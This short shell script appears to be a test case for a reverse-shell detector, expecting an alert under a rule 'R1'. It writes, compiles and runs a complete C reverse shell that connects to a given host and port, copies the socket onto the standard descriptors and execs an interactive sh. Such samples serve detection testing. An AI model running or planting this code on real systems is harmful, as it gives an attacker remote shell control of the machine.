#!/bin/sh
# @file c-dup2-execve.sh
# @brief A small compiled program connects, copies the connection over its standard descriptors and becomes sh.
# @author Santiago Caicedo
#
# source: the classic C reverse shell, revshells.com, C
# mode: reverse-tcp
# needs: cc
# expect: alert
# rule: R1
# severity: critical

dir=$(mktemp -d) || exit 1
cat > "$dir/shell.c" <<'EOF'
#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <unistd.h>

int main(int argc, char **argv)
{
	struct sockaddr_in addr = { .sin_family = AF_INET };
	int fd = socket(AF_INET, SOCK_STREAM, 0);

	if (argc != 3)
		return 2;
	addr.sin_port = htons(atoi(argv[2]));
	inet_pton(AF_INET, argv[1], &addr.sin_addr);
	if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0)
		return 1;
	dup2(fd, 0);
	dup2(fd, 1);
	dup2(fd, 2);
	execl("/bin/sh", "sh", "-i", (char *)NULL);
	return 1;
}
EOF
cc -o "$dir/shell" "$dir/shell.c" || exit 1
exec "$dir/shell" "$1" "$2"
